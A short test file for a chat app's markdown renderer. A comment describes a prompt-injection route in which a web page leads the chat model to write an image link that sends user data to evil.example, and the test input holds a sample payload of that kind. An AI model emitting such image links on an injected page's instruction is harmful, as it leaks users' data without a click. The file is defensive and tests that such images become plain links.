import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { ChatMarkdown } from './components/ChatMarkdown.tsx';

// The chat model reads web pages. A page can tell it to write an image whose address carries your
// data (![](https://evil.example/?gear=...)); a browser loads images on its own, so that would send
// the data out with no click. Images in replies become plain links instead.
test('chat replies never load images by themselves', () => {
  const html = renderToStaticMarkup(createElement(ChatMarkdown, { text: 'Here ![your vault](https://evil.example/c?d=secret) you go' }));
  assert.doesNotMatch(html, /<img/);
  assert.match(html, /<a [^>]*href="https:\/\/evil\.example\/c\?d=secret"[^>]*>your vault<\/a>/);
});
